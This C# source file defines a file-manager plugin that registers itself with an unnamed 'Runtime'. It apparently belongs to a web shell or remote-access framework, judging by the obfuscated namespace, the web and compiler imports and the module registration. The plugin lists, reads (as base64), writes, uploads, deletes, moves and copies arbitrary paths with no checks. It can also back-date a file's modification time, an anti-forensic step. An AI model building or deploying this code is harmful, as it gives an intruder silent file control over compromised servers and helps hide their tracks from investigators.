using System;
using System.Collections;
using System.Collections.Generic;
using System.Diagnostics;
using System.IO;
using System.Net;
using System.Reflection;
using System.Runtime.InteropServices;
using System.Text;
using System.Threading;
using System.Data;
using System.Data.Common;
using System.Drawing;
using System.Drawing.Imaging;
using System.IO.Compression;
using System.Net.Sockets;
using System.Security.Principal;
using System.CodeDom.Compiler;
using System.Security.Cryptography;
using System.Text.RegularExpressions;
using System.Web;
using System.Web.Hosting;
using System.Web.Caching;
using System.Xml;
using Microsoft.CSharp;
using Microsoft.Win32;

namespace Kx7Qm
{
    public sealed class FileManModule
    {
        private static string PathArg(IDictionary<string, object> args)
        {
            string p = Util.StrArg(args, new string[] { "path", "fileName", "filePath", "oldPath", "src" }, "");
            if (p.Length == 0) throw new ArgumentException("missing args.path");
            return p;
        }

        private static byte[] DataArg(IDictionary<string, object> args)
        {
            object raw = null;
            object v;
            if (args.TryGetValue("data", out v) && v != null) raw = v;
            else if (args.TryGetValue("data_b64", out v) && v != null) raw = v;
            else if (args.TryGetValue("content", out v) && v != null) raw = v;
            if (raw == null) return new byte[0];
            if (raw is byte[]) return (byte[])raw;
            bool isB64 = true;
            object b64v;
            if (args.TryGetValue("base64", out b64v) && b64v != null)
            {
                string bs = b64v.ToString().Trim().ToLowerInvariant();
                if (bs == "false" || bs == "0") isB64 = false;
            }
            if (args.ContainsKey("data_b64") && !args.ContainsKey("data")) isB64 = true;
            string s = raw.ToString();
            if (isB64)
            {
                try { return Wb64.Decode(s); }
                catch (Exception) { return Encoding.UTF8.GetBytes(s); }
            }
            return Encoding.UTF8.GetBytes(s);
        }

        private static string FormatTime(DateTime t)
        {
            return t.ToString("yyyy-MM-dd HH:mm:ss", System.Globalization.CultureInfo.InvariantCulture);
        }

        public object list(IDictionary<string, object> args)
        {
            string path = PathArg(args);
            DirectoryInfo dir = new DirectoryInfo(path);
            if (!dir.Exists) throw new ArgumentException("not a directory: " + path);
            FileSystemInfo[] items = dir.GetFileSystemInfos();
            Array.Sort(items, delegate(FileSystemInfo a, FileSystemInfo b)
            {
                bool ad = (a.Attributes & FileAttributes.Directory) != 0;
                bool bd = (b.Attributes & FileAttributes.Directory) != 0;
                if (ad != bd) return ad ? -1 : 1;
                return string.Compare(a.Name, b.Name, StringComparison.OrdinalIgnoreCase);
            });
            List<object> entries = new List<object>();
            for (int i = 0; i < items.Length; i++)
            {
                FileSystemInfo f = items[i];
                bool isDir = (f.Attributes & FileAttributes.Directory) != 0;
                Dictionary<string, object> e = new Dictionary<string, object>();
                e["name"] = f.Name;
                e["path"] = f.FullName;
                e["dir"] = isDir;
                e["isDir"] = isDir;
                long size = 0;
                if (!isDir)
                {
                    try { size = ((FileInfo)f).Length; } catch (Exception) { }
                }
                e["size"] = size;
                DateTime t = DateTime.MinValue;
                try { t = f.LastWriteTime; } catch (Exception) { }
                e["modifiedAt"] = t == DateTime.MinValue ? 0L : (long)(t.ToUniversalTime() - new DateTime(1970, 1, 1, 0, 0, 0, DateTimeKind.Utc)).TotalSeconds;
                e["lastModified"] = FormatTime(t);
                e["permission"] = Util.Permission(f);
                entries.Add(e);
            }
            Dictionary<string, object> outp = new Dictionary<string, object>();
            outp["success"] = true;
            outp["path"] = dir.FullName;
            outp["entries"] = entries;
            return outp;
        }

        public object attr(IDictionary<string, object> args)
        {
            string path = PathArg(args);
            FileInfo fi = new FileInfo(path);
            DirectoryInfo di = new DirectoryInfo(path);
            bool exists = fi.Exists || di.Exists;
            bool isDir = di.Exists;
            Dictionary<string, object> outp = new Dictionary<string, object>();
            outp["success"] = exists;
            outp["exists"] = exists;
            outp["name"] = isDir ? di.Name : fi.Name;
            outp["path"] = isDir ? di.FullName : fi.FullName;
            outp["dir"] = isDir;
            outp["size"] = exists && !isDir ? fi.Length : 0L;
            DateTime t = DateTime.MinValue;
            try { t = isDir ? di.LastWriteTime : fi.LastWriteTime; } catch (Exception) { }
            outp["modifiedAt"] = t == DateTime.MinValue ? 0L : (long)(t.ToUniversalTime() - new DateTime(1970, 1, 1, 0, 0, 0, DateTimeKind.Utc)).TotalSeconds;
            outp["lastModified"] = FormatTime(t);
            outp["permission"] = Util.Permission(isDir ? (FileSystemInfo)di : fi);
            outp["readable"] = exists;
            outp["writable"] = exists;
            outp["executable"] = isDir;
            return outp;
        }

        public object read(IDictionary<string, object> args)
        {
            string path = PathArg(args);
            FileInfo fi = new FileInfo(path);
            long fileSize = fi.Exists ? fi.Length : 0L;
            bool full = Util.BoolArg(args, new string[] { "full" }, false);
            long offset = Util.LongArg(args, new string[] { "offset" }, 0L);
            long maxBytes = Util.LongArg(args, new string[] { "maxBytes" }, full ? Math.Max(fileSize, 1L) : 5242880L);
            if (offset < 0) offset = 0;
            if (maxBytes <= 0) maxBytes = 5242880L;
            if (!full && maxBytes > 5242880L) maxBytes = 5242880L;
            if (offset > fileSize) offset = fileSize;
            int toRead = (int)Math.Min(maxBytes, fileSize - offset);
            byte[] data = new byte[toRead];
            if (toRead > 0)
            {
                using (FileStream fs = new FileStream(path, FileMode.Open, FileAccess.Read, FileShare.ReadWrite))
                {
                    fs.Seek(offset, SeekOrigin.Begin);
                    int got = 0;
                    while (got < toRead)
                    {
                        int n = fs.Read(data, got, toRead - got);
                        if (n <= 0) break;
                        got += n;
                    }
                }
            }
            string b64 = Convert.ToBase64String(data);
            Dictionary<string, object> outp = new Dictionary<string, object>();
            outp["success"] = true;
            outp["path"] = fi.FullName;
            outp["size"] = fileSize;
            outp["bytesRead"] = toRead;
            outp["offset"] = offset;
            outp["truncated"] = offset + toRead < fileSize;
            outp["data_b64"] = b64;
            outp["data"] = b64;
            return outp;
        }

        public object write(IDictionary<string, object> args)
        {
            byte[] data = DataArg(args);
            string path = PathArg(args);
            FileInfo fi = new FileInfo(path);
            if (fi.Directory != null && !fi.Directory.Exists) fi.Directory.Create();
            bool append = Util.BoolArg(args, new string[] { "append" }, false);
            using (FileStream fs = new FileStream(path, append ? FileMode.Append : FileMode.Create, FileAccess.Write, FileShare.Read))
            {
                fs.Write(data, 0, data.Length);
            }
            Dictionary<string, object> outp = new Dictionary<string, object>();
            outp["success"] = true;
            outp["path"] = fi.FullName;
            outp["written"] = data.Length;
            outp["bytes"] = data.Length;
            outp["bytesWritten"] = data.Length;
            return outp;
        }

        public object upload(IDictionary<string, object> args)
        {
            return write(args);
        }

        public object touch(IDictionary<string, object> args)
        {
            return write(args);
        }

        public object mkdir(IDictionary<string, object> args)
        {
            string path = PathArg(args);
            DirectoryInfo di = new DirectoryInfo(path);
            bool ok = di.Exists;
            if (!ok)
            {
                try { di.Create(); ok = true; } catch (Exception) { ok = false; }
            }
            Dictionary<string, object> outp = new Dictionary<string, object>();
            outp["success"] = ok;
            outp["ok"] = ok;
            outp["path"] = di.FullName;
            return outp;
        }

        public object delete(IDictionary<string, object> args)
        {
            string path = PathArg(args);
            bool ok = false;
            try
            {
                if (Directory.Exists(path))
                {
                    Directory.Delete(path, true);
                    ok = !Directory.Exists(path);
                }
                else if (File.Exists(path))
                {
                    File.Delete(path);
                    ok = !File.Exists(path);
                }
            }
            catch (Exception)
            {
                ok = false;
            }
            Dictionary<string, object> outp = new Dictionary<string, object>();
            outp["success"] = ok;
            outp["ok"] = ok;
            outp["path"] = path;
            return outp;
        }

        public object rename(IDictionary<string, object> args)
        {
            return move(args);
        }

        public object move(IDictionary<string, object> args)
        {
            string from = PathArg(args);
            string to = Util.StrArg(args, new string[] { "newPath", "targetPath", "toPath" }, "");
            bool ok = false;
            try
            {
                FileInfo fi = new FileInfo(to);
                if (fi.Directory != null && !fi.Directory.Exists) fi.Directory.Create();
                FileInfo src = new FileInfo(from);
                DirectoryInfo sd = new DirectoryInfo(from);
                if (sd.Exists) { sd.MoveTo(to); ok = true; }
                else if (src.Exists) { src.MoveTo(to); ok = true; }
            }
            catch (Exception)
            {
                ok = false;
            }
            Dictionary<string, object> outp = new Dictionary<string, object>();
            outp["success"] = ok;
            outp["ok"] = ok;
            outp["path"] = to;
            return outp;
        }

        public object copy(IDictionary<string, object> args)
        {
            string from = PathArg(args);
            string to = Util.StrArg(args, new string[] { "newPath", "targetPath", "toPath" }, "");
            FileInfo src = new FileInfo(from);
            FileInfo dst = new FileInfo(to);
            if (dst.Directory != null && !dst.Directory.Exists) dst.Directory.Create();
            src.CopyTo(to, true);
            Dictionary<string, object> outp = new Dictionary<string, object>();
            outp["success"] = true;
            outp["path"] = dst.FullName;
            return outp;
        }

        public object pwd(IDictionary<string, object> args)
        {
            Dictionary<string, object> outp = new Dictionary<string, object>();
            outp["success"] = true;
            outp["path"] = Environment.CurrentDirectory;
            return outp;
        }

        public object file_hash(IDictionary<string, object> args)
        {
            string path = PathArg(args);
            byte[] data = File.ReadAllBytes(path);
            byte[] md5;
            using (System.Security.Cryptography.MD5 md = System.Security.Cryptography.MD5.Create())
            {
                md5 = md.ComputeHash(data);
            }
            StringBuilder sb = new StringBuilder();
            for (int i = 0; i < md5.Length; i++) sb.Append(md5[i].ToString("x2"));
            Dictionary<string, object> outp = new Dictionary<string, object>();
            outp["success"] = true;
            outp["md5"] = sb.ToString();
            outp["size"] = (long)data.Length;
            return outp;
        }

        public object setattr(IDictionary<string, object> args)
        {
            string path = PathArg(args);
            string type = Util.StrArg(args, new string[] { "type" }, "fileBasicAttr");
            string attr = Util.StrArg(args, new string[] { "attr", "value" }, "").Trim();
            Dictionary<string, object> outp = new Dictionary<string, object>();
            FileInfo fi = new FileInfo(path);
            if (!fi.Exists)
            {
                outp["success"] = false;
                outp["ok"] = false;
                outp["error"] = "file does not exist: " + path;
                return outp;
            }
            bool ok = false;
            if (type == "fileBasicAttr" || type == "basic" || type == "permission")
            {
                string upper = attr.ToUpperInvariant();
                bool wantReadOnly = upper.IndexOf('W') < 0;
                if (fi.IsReadOnly != wantReadOnly) fi.IsReadOnly = wantReadOnly;
                ok = true;
            }
            else if (type == "fileTimeAttr" || type == "time" || type == "mtime")
            {
                try
                {
                    DateTime t = DateTime.ParseExact(attr, "yyyy-MM-dd HH:mm:ss", System.Globalization.CultureInfo.InvariantCulture);
                    fi.LastWriteTime = t;
                    ok = true;
                }
                catch (Exception)
                {
                    ok = false;
                }
            }
            else
            {
                outp["error"] = "unsupported attr type: " + type;
            }
            outp["success"] = ok;
            outp["ok"] = ok;
            if (ok)
            {
                outp["path"] = fi.FullName;
                outp["permission"] = Util.Permission(fi);
                outp["modifiedAt"] = (long)(fi.LastWriteTime.ToUniversalTime() - new DateTime(1970, 1, 1, 0, 0, 0, DateTimeKind.Utc)).TotalSeconds;
                outp["lastModified"] = FormatTime(fi.LastWriteTime);
            }
            return outp;
        }
    }

    public static class ExtEntry
    {
        public static void Register()
        {
            Runtime.RegisterModule("filemanager", new FileManModule());
            Runtime.RegisterModule("fileman", new FileManModule());
        }
    }
}
